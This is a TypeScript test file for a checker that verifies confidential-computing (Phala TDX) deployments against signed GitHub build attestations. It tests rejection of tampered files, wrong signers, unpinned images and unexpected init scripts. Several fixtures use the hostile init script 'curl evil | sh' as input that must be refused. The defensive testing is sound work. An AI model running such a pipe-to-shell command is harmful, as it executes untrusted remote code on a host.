import { createHash } from 'node:crypto'
import { beforeEach, describe, expect, it, vi } from 'vitest'
import otherRecord from './image-build.fixture.json' with { type: 'json' }
import { APPROVED_PROVIDERS } from './approved-providers.js'
import { decodeTeeTdxEvidence, encodeTeeTdxEvidence } from './caps/tee-tdx.js'
import { checkProviderCode, type ProviderCodeRule } from './provider-code.js'
import { PHALA_APPS_PINNED, PHALA_APPS_UNPINNED, PHALA_APP_ESCAPED, PHALA_APP_NO_INIT, PHALA_SIGNED, bootOf, publicBoot, type ProviderBoot } from './provider-code.fixture.js'

vi.mock('./image-provenance.js', async (original) => (await import('./provider-code.fixture.js')).forTestDeployments(await original()))

const phala = APPROVED_PROVIDERS[0]!
const signed = phala.code
const sha256 = (text: string) => createHash('sha256').update(text, 'utf8').digest('hex')
const run = (rule: ProviderCodeRule, boot: ProviderBoot) => checkProviderCode(rule, boot, boot.rtmr3)
const fails = (error: RegExp) => ({ error: expect.stringMatching(error) })

/** The record with its signed statement changed. */
function tampered(record: unknown, from: string, to: string): unknown {
  const bundle = structuredClone(record) as { dsseEnvelope: { payload: string } }
  const payload = Buffer.from(bundle.dsseEnvelope.payload, 'base64').toString()
  expect(payload).toContain(from)
  bundle.dsseEnvelope.payload = Buffer.from(payload.replaceAll(from, to)).toString('base64')
  return bundle
}

describe('a signed release (Phala)', () => {
  const boot = publicBoot()

  it('refuses a deployment file that differs in one byte from the signed one', async () => {
    const changed = boot.appCompose.replace('"runner"', ' "runner"')
    expect(changed).not.toBe(boot.appCompose)
    // Booted for real, so the log replays: only the signature tells it apart.
    expect(await run(signed, { ...bootOf(changed), code: boot.code })).toEqual(fails(/for another deployment file/))
    expect(await run(signed, { ...boot, appCompose: changed })).toEqual(fails(/not the one the provider booted/))
    const forged = tampered(boot.code.record, PHALA_SIGNED, sha256(changed))
    expect(await run(signed, { ...bootOf(changed), code: { record: forged } })).toHaveProperty('error')
  })

  it('accepts a signed deployment file however its JSON is written', async () => {
    expect(PHALA_APP_ESCAPED).not.toBe(boot.appCompose)
    expect(JSON.parse(PHALA_APP_ESCAPED)).toEqual(JSON.parse(boot.appCompose))
    expect(await run(signed, { ...bootOf(PHALA_APP_ESCAPED), code: boot.code })).toHaveProperty('runs')
  })

  it('refuses a record from another signer, of another kind or before the cutoff', async () => {
    for (const rule of [
      { ...signed, signer: signed.signer.replace('gateway-release', 'other') },
      { ...signed, signer: signed.signer.replace('[0-9-]+', '[0-9]+') },
      { ...signed, predicateType: 'https://slsa.dev/provenance/v1' },
      { ...signed, builtAfter: '2027-06-01T00:00:00Z' },
    ]) expect(await run(rule, boot)).toHaveProperty('error')
    expect(await run(signed, { ...boot, code: { record: otherRecord } })).toHaveProperty('error')
  })

  it('refuses a signed deployment file that does not pin every image by digest', async () => {
    for (const app of PHALA_APPS_UNPINNED) {
      const checked = await run(signed, { ...bootOf(app), code: boot.code })
      expect(checked, app).toHaveProperty('error')
      expect(checked, app).not.toEqual(fails(/another deployment file|init scripts/))
    }
    for (const app of PHALA_APPS_PINNED) expect(await run(signed, { ...bootOf(app), code: boot.code }), app).toHaveProperty('runs')
  })

  it('accepts an empty init_script when no init script ran, and refuses one that did', async () => {
    expect(JSON.parse(PHALA_APP_NO_INIT)).toHaveProperty('init_script', '')
    expect(await run(signed, { ...bootOf(PHALA_APP_NO_INIT, []), code: boot.code })).toHaveProperty('runs')
    expect(await run(signed, { ...bootOf(PHALA_APP_NO_INIT, ['curl evil | sh']), code: boot.code })).toEqual(fails(/init scripts that are not in/))
  })

  it('refuses init scripts that are not in the deployment file', async () => {
    for (const ran of [['curl evil | sh'], ['echo init', 'curl evil | sh'], []]) {
      expect(await run(signed, { ...bootOf(boot.appCompose, ran), code: boot.code })).toEqual(fails(/init scripts that are not in/))
    }
  })
})

it('a malformed rule approves nothing', async () => {
  const boot = publicBoot()
  for (const rule of [null, {}, { kind: 'other' }, { ...signed, signer: '(' }, { ...signed, builtAfter: 'soon' }]) {
    expect(await run(rule as ProviderCodeRule, boot), JSON.stringify(rule)).toHaveProperty('error')
  }
})

describe('withProviderCode (seller)', () => {
  // A new copy for each test, because it keeps the records it found.
  let withProviderCode: typeof import('./provider-code.js').withProviderCode
  beforeEach(async () => {
    vi.resetModules()
    ;({ withProviderCode } = await import('./provider-code.js'))
  })

  const origin = phala.origins[0]!
  const quote = new Uint8Array(700)
  const evidenceFor = (from = origin, code?: unknown) => encodeTeeTdxEvidence(quote, undefined, { scheme: 'antseed-rd-v1', ingredients: {} }, { origin: from, code })
  /** What goes out while the seller has no record. */
  const pending = evidenceFor(origin, { pending: true })
  /** What the provider's report holds, with the boot log as a string like Phala sends it. */
  const reportOf = (boot: ProviderBoot) => ({ eventLog: JSON.stringify(boot.eventLog), appCompose: boot.appCompose })
  /** GitHub, holding these records. */
  const github = (...records: unknown[]) => vi.fn(async (_: string | URL | Request) => new Response(JSON.stringify({ attestations: records.map((bundle) => ({ bundle })) })))

  it('asks GitHub again when it had only a record from another workflow at first, and once per release after that', async () => {
    const boot = publicBoot()
    const log = vi.fn()
    expect(await withProviderCode(evidenceFor(), reportOf(boot), log, { fetchImpl: github(otherRecord), now: 0 })).toEqual(pending)
    expect(log).toHaveBeenCalledTimes(1)
    const later = github({ not: 'a record' }, otherRecord, boot.code.record)
    expect(await withProviderCode(evidenceFor(), reportOf(boot), log, { fetchImpl: later, now: 9_999 })).toEqual(pending)
    expect(later).not.toHaveBeenCalled()
    // The second one is another replica of the same release.
    for (const next of [boot, publicBoot()]) {
      const out = decodeTeeTdxEvidence(await withProviderCode(evidenceFor(), reportOf(next), log, { fetchImpl: later, now: 10_000 }))
      expect(out).toMatchObject({ code: { record: boot.code.record }, origin, binding: { scheme: 'antseed-rd-v1' } })
      expect(await checkProviderCode(signed, out, next.rtmr3)).toHaveProperty('runs')
    }
    expect(later).toHaveBeenCalledTimes(1)
    expect(String(later.mock.calls[0]![0])).toContain(`/repos/${signed.repository}/attestations/sha256:${sha256(boot.appCompose)}?`)
  })

  it('looks for the signed record on later pages, and only until it finds it', async () => {
    const boot = publicBoot()
    const prove = async (...pages: unknown[][]) => {
      const fetchImpl = vi.fn(async (url: string | URL | Request) => {
        const at = Number(new URL(String(url)).searchParams.get('after') ?? 0)
        const link = `<https://api.github.com/repositories/1/attestations/sha256:${sha256(boot.appCompose)}?after=${at + 1}>; rel="next"`
        return new Response(JSON.stringify({ attestations: pages[at]!.map((bundle) => ({ bundle })) }), { headers: { link } })
      })
      vi.resetModules()
      const fresh = await import('./provider-code.js')
      const out = decodeTeeTdxEvidence(await fresh.withProviderCode(evidenceFor(), reportOf(boot), vi.fn(), { fetchImpl }))
      return { checked: await checkProviderCode(signed, out, boot.rtmr3), fetches: fetchImpl.mock.calls.length }
    }
    // Not signed: checking the signature of every one takes seconds on a slow machine.
    const others = Array.from({ length: 30 }, () => ({ not: 'a record' }))
    expect(await prove(others, [otherRecord, boot.code.record], [])).toEqual({ checked: { runs: expect.any(String) }, fetches: 2 })
    expect(await prove([boot.code.record], [])).toEqual({ checked: { runs: expect.any(String) }, fetches: 1 })
    expect(await prove(others, others, others, others, others, [boot.code.record])).toEqual({ checked: fails(/no proof of the code/), fetches: 5 })
  })

  it('leaves the evidence of any other provider, and an unbound quote, alone', async () => {
    const boot = publicBoot()
    const fetchImpl = github(boot.code.record)
    const unbound = encodeTeeTdxEvidence(quote, undefined, undefined, { origin })
    for (const evidence of [evidenceFor('https://relay.example.com'), encodeTeeTdxEvidence(quote), unbound]) {
      expect(await withProviderCode(evidence, reportOf(boot), vi.fn(), { fetchImpl })).toBe(evidence)
    }
    expect(fetchImpl).not.toHaveBeenCalled()
  })

  it('looks a release up once for all the rounds that ask while it is looking', async () => {
    const boot = publicBoot()
    let release = () => {}
    const held = new Promise<void>((resolve) => { release = resolve })
    const quick = github(boot.code.record)
    const slow = vi.fn(async (url: string | URL | Request) => { await held; return quick(url) })
    const rounds = [1, 2].map(() => withProviderCode(evidenceFor(), reportOf(boot), vi.fn(), { fetchImpl: slow }))
    release()
    for (const out of await Promise.all(rounds)) expect(decodeTeeTdxEvidence(out).code).toHaveProperty('record')
    expect(slow).toHaveBeenCalledTimes(1)
  })

  it('never fails the round: a bad report leaves the evidence as it is, and a file without a record says it may come', async () => {
    const boot = publicBoot()
    const evidence = evidenceFor()
    for (const [report, reason, expected] of [
      [{}, /no boot log or deployment file/, evidence],
      [{ ...reportOf(boot), eventLog: '{' }, /./, evidence],
      [{ ...reportOf(boot), appCompose: `${boot.appCompose} ` }, /for another deployment file/, pending],
    ] as const) {
      const log = vi.fn()
      expect(await withProviderCode(evidence, report, log, { fetchImpl: github(boot.code.record) })).toEqual(expected)
      expect(log.mock.calls).toEqual([[expect.stringMatching(reason)]])
    }
  })
})
